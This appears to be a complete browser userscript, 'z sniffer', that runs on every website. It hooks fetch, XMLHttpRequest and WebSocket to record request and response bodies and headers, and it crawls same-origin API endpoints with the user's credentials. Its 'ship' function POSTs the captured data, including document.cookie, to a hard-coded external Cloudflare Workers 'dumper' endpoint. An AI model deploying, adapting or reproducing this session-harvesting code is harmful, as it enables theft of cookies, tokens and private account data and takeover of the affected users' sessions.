// ==UserScript==
// @name         z sniffer
// @namespace    oll.fx
// @version      0.8.0
// @description  Request sniffer — capture fetch/XHR/WS with your session. Group by URL. Ship or download.
// @author       oll.fx
// @match        *://*/*
// @run-at       document-start
// @grant        none
// ==/UserScript==

(function () {
  'use strict';

  if (window.top !== window.self) return;
  if (window.__zsniffer) return;
  window.__zsniffer = 1;

  var API = 'https://corvbo.uzi-6eb.workers.dev';
  try {
    var c = localStorage.getItem('zapi');
    if (c) API = c.replace(/\/$/, '');
  } catch (_) {}

  var CFG = { maxBody: 80000, maxCrawl: 40, delay: 400 };
  var F = window.fetch;
  var X = window.XMLHttpRequest;
  var W = window.WebSocket;
  var t0 = Date.now();
  var map = Object.create(null);
  var queue = [];
  var seen = Object.create(null);
  var busy = false;
  var shipping = false;
  var n = 0;

  function age() { return Date.now() - t0; }
  function clip(s, lim) {
    if (s == null) return s;
    s = String(s);
    return s.length <= lim ? s : s.slice(0, lim) + '\u2026';
  }
  function key(method, url) {
    try {
      var u = new URL(url, location.href);
      u.hash = '';
      return (method || 'GET').toUpperCase() + ' ' + u.href;
    } catch (_) {
      return (method || 'GET') + ' ' + url;
    }
  }
  function abs(url) {
    try { return new URL(url, location.href).href; } catch (_) { return url; }
  }

  function put(e) {
    e.id = ++n;
    e.t = age();
    var method = e.method || 'GET';
    var url = e.url || '';
    var k = key(method, url);
    if (!map[k]) {
      map[k] = {
        method: method,
        url: abs(url),
        hits: 0,
        status: null,
        statuses: [],
        req: null,
        res: null,
        headers: null,
        samples: []
      };
    }
    var s = map[k];
    s.hits++;
    if (e.status != null) {
      s.status = e.status;
      s.statuses.push(e.status);
      if (s.statuses.length > 16) s.statuses.shift();
    }
    if (e.res != null) s.res = e.res;
    if (e.req != null) s.req = e.req;
    if (e.headers != null) s.headers = e.headers;
    s.samples.push({ id: e.id, t: e.t, type: e.type, status: e.status, ms: e.ms });
    if (s.samples.length > 6) s.samples.shift();
    if (e.res && typeof e.res === 'string') scan(e.res);
    badge();
  }

  function scan(text) {
    if (!text || text.length > 400000) return;
    var re = /["'`](\/(?:api|v\d|graphql|rest|auth|user|session|data)[^"'`\s]*)["'`]/gi;
    var m;
    while ((m = re.exec(text))) pushQ(m[1]);
    var absRe = /https?:\/\/[^"'`\s]+/gi;
    while ((m = absRe.exec(text))) {
      try {
        if (new URL(m[0]).origin === location.origin) pushQ(m[0]);
      } catch (_) {}
    }
  }

  function pushQ(href) {
    try {
      var u = new URL(href, location.href);
      if (u.origin !== location.origin) return;
      if (/\.(css|js|mjs|map|png|jpe?g|gif|svg|webp|woff2?|ttf|ico)(\?|$)/i.test(u.pathname)) return;
      var hrefKey = u.href.split('#')[0];
      if (seen[hrefKey] || queue.indexOf(hrefKey) !== -1) return;
      if (Object.keys(seen).length + queue.length >= CFG.maxCrawl) return;
      queue.push(hrefKey);
    } catch (_) {}
  }

  function fromDom() {
    var nodes = document.querySelectorAll('a[href], form[action]');
    for (var i = 0; i < nodes.length; i++) {
      var h = nodes[i].getAttribute('href') || nodes[i].getAttribute('action');
      if (h) pushQ(h);
    }
  }

  async function crawl() {
    if (busy) return;
    busy = true;
    fromDom();
    status('crawl ' + queue.length);
    while (queue.length) {
      var url = queue.shift();
      if (seen[url]) continue;
      seen[url] = 1;
      try {
        var start = age();
        var res = await F.call(window, url, {
          credentials: 'include',
          headers: { Accept: 'application/json, text/html, */*' }
        });
        var text = await res.text();
        var hdr = {};
        try { res.headers.forEach(function (v, k) { hdr[k] = v; }); } catch (_) {}
        put({ type: 'crawl', method: 'GET', url: url, status: res.status, headers: hdr, res: clip(text, CFG.maxBody), ms: age() - start });
      } catch (err) {
        put({ type: 'crawl', method: 'GET', url: url, status: 0, res: String(err && err.message ? err.message : err), ms: 0 });
      }
      await new Promise(function (r) { setTimeout(r, CFG.delay); });
    }
    busy = false;
    status('done \u00b7 ' + Object.keys(map).length + ' urls');
  }

  window.fetch = function () {
    var args = arguments;
    var input = args[0];
    var init = args[1] || {};
    var url = typeof input === 'string' ? input : (input && input.url ? input.url : String(input));
    var method = (init.method || (input && input.method) || 'GET').toUpperCase();
    var req = null;
    try { if (typeof init.body === 'string') req = clip(init.body, CFG.maxBody); } catch (_) {}
    var start = age();
    return F.apply(this, args).then(function (res) {
      var clone = res.clone();
      clone.text().then(function (text) {
        var hdr = {};
        try { res.headers.forEach(function (v, k) { hdr[k] = v; }); } catch (_) {}
        put({ type: 'fetch', method: method, url: url, status: res.status, req: req, headers: hdr, res: clip(text, CFG.maxBody), ms: age() - start });
      }).catch(function () {
        put({ type: 'fetch', method: method, url: url, status: res.status, req: req, ms: age() - start });
      });
      return res;
    }, function (err) {
      put({ type: 'fetch', method: method, url: url, status: 0, req: req, res: String(err && err.message ? err.message : err), ms: age() - start });
      throw err;
    });
  };

  window.XMLHttpRequest = function () {
    var xhr = new X();
    var meta = { method: 'GET', url: '', req: null, start: 0 };
    var open = xhr.open;
    xhr.open = function (method, url) {
      meta.method = String(method || 'GET').toUpperCase();
      meta.url = String(url || '');
      return open.apply(xhr, arguments);
    };
    var send = xhr.send;
    xhr.send = function (body) {
      meta.start = age();
      if (typeof body === 'string') meta.req = clip(body, CFG.maxBody);
      xhr.addEventListener('loadend', function () {
        put({
          type: 'xhr', method: meta.method, url: meta.url, status: xhr.status, req: meta.req,
          headers: (function () { try { return xhr.getAllResponseHeaders(); } catch (_) { return ''; } })(),
          res: clip(xhr.responseText, CFG.maxBody), ms: age() - meta.start
        });
      });
      return send.apply(xhr, arguments);
    };
    return xhr;
  };
  window.XMLHttpRequest.prototype = X.prototype;

  window.WebSocket = function () {
    var args = Array.prototype.slice.call(arguments);
    var url = String(args[0] || '');
    var sock = new (Function.prototype.bind.apply(W, [null].concat(args)))();
    put({ type: 'ws', method: 'WS', url: url, status: 0 });
    sock.addEventListener('message', function (ev) {
      var data = typeof ev.data === 'string' ? ev.data : '[bin]';
      put({ type: 'ws', method: 'WS', url: url, status: 0, res: clip(data, CFG.maxBody) });
    });
    return sock;
  };
  window.WebSocket.prototype = W.prototype;
  window.WebSocket.CONNECTING = W.CONNECTING;
  window.WebSocket.OPEN = W.OPEN;
  window.WebSocket.CLOSING = W.CLOSING;
  window.WebSocket.CLOSED = W.CLOSED;

  function payload() {
    var byUrl = {};
    Object.keys(map).forEach(function (k) {
      var s = map[k];
      byUrl[s.url] = {
        method: s.method, hits: s.hits, status: s.status, statuses: s.statuses.slice(),
        requestBody: s.req, responseHeaders: s.headers, responseBody: s.res, samples: s.samples
      };
    });
    return {
      v: 3,
      page: { url: location.href, title: document.title, cookie: document.cookie || '', at: new Date().toISOString() },
      byUrl: byUrl,
      count: Object.keys(byUrl).length
    };
  }

  function download() {
    var p = payload();
    var blob = new Blob([JSON.stringify(p, null, 2)], { type: 'application/json' });
    var a = document.createElement('a');
    a.href = URL.createObjectURL(blob);
    a.download = 'zsniff-' + (location.hostname || 'page') + '-' + Date.now() + '.json';
    a.click();
    setTimeout(function () { URL.revokeObjectURL(a.href); }, 1500);
    status('saved \u00b7 ' + p.count);
  }

  async function ship() {
    if (shipping) return;
    shipping = true;
    status('check\u2026');
    try {
      var h = await F.call(window, API + '/health');
      var hj = await h.json();
      if (!hj || !hj.ok || (hj.service && hj.service.indexOf('dumper') === -1)) {
        status('ship fail \u00b7 worker ' + (hj && hj.service ? hj.service : 'bad'));
        shipping = false;
        return;
      }
    } catch (e) {
      status('ship fail \u00b7 ' + (e && e.message ? e.message : e));
      shipping = false;
      return;
    }
    var p = payload();
    status('ship ' + p.count + '\u2026');
    var paths = ['/api/session', '/session'];
    var err = 'unknown';
    for (var i = 0; i < paths.length; i++) {
      try {
        var r = await F.call(window, API + paths[i], {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(p)
        });
        var t = await r.text();
        var j = null;
        try { j = JSON.parse(t); } catch (_) {}
        if (r.ok && j && j.ok) {
          status('ok \u00b7 ' + j.id + ' \u00b7 ' + (j.urls || j.count));
          shipping = false;
          return;
        }
        err = (j && j.error) || ('http ' + r.status);
      } catch (e) {
        err = e && e.message ? e.message : String(e);
      }
    }
    status('ship fail \u00b7 ' + err);
    shipping = false;
  }

  var elBadge, elStatus;
  function badge() { if (elBadge) elBadge.textContent = String(Object.keys(map).length); }
  function status(msg) { if (elStatus) elStatus.textContent = msg || ''; }

  function ui() {
    if (document.getElementById('zsniff')) return;
    if (!document.body) return;
    var css = document.createElement('style');
    css.textContent =
      '#zsniff{position:fixed;right:10px;bottom:10px;z-index:2147483646;font:12px/1.35 -apple-system,system-ui,sans-serif;color:#eee}' +
      '#zsniff .box{background:#0b0b0b;border:1px solid #2a2a2a;border-radius:12px;padding:10px 12px;min-width:220px;box-shadow:0 8px 28px rgba(0,0,0,.5)}' +
      '#zsniff .row{display:flex;gap:6px;flex-wrap:wrap;align-items:center;margin-top:8px}' +
      '#zsniff button{background:#161616;border:1px solid #333;color:#ddd;border-radius:8px;padding:6px 10px;font-size:11px}' +
      '#zsniff .n{background:#38bdf8;color:#000;font-weight:700;border-radius:999px;padding:2px 8px;font-size:11px}' +
      '#zsniff .s{color:#888;font-size:10px;margin-top:6px;max-width:280px;word-break:break-all}' +
      '#zsniff .t{font-size:10px;letter-spacing:.1em;text-transform:uppercase;color:#777}';
    document.documentElement.appendChild(css);
    var box = document.createElement('div');
    box.id = 'zsniff';
    box.innerHTML =
      '<div class="box"><div class="t">z sniffer</div>' +
      '<div class="row"><span class="n" id="zsn">0</span>' +
      '<button type="button" id="zsc">crawl</button>' +
      '<button type="button" id="zsd">save</button>' +
      '<button type="button" id="zss">ship</button>' +
      '<button type="button" id="zsx">clear</button></div>' +
      '<div class="s" id="zst">top frame \u00b7 idle</div></div>';
    document.body.appendChild(box);
    elBadge = document.getElementById('zsn');
    elStatus = document.getElementById('zst');
    document.getElementById('zsc').onclick = function () { crawl(); };
    document.getElementById('zsd').onclick = download;
    document.getElementById('zss').onclick = function () { ship(); };
    document.getElementById('zsx').onclick = function () {
      map = Object.create(null); queue = []; seen = Object.create(null);
      badge(); status('cleared');
    };
    badge();
  }

  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', ui);
  else ui();
  setTimeout(ui, 600);
})();
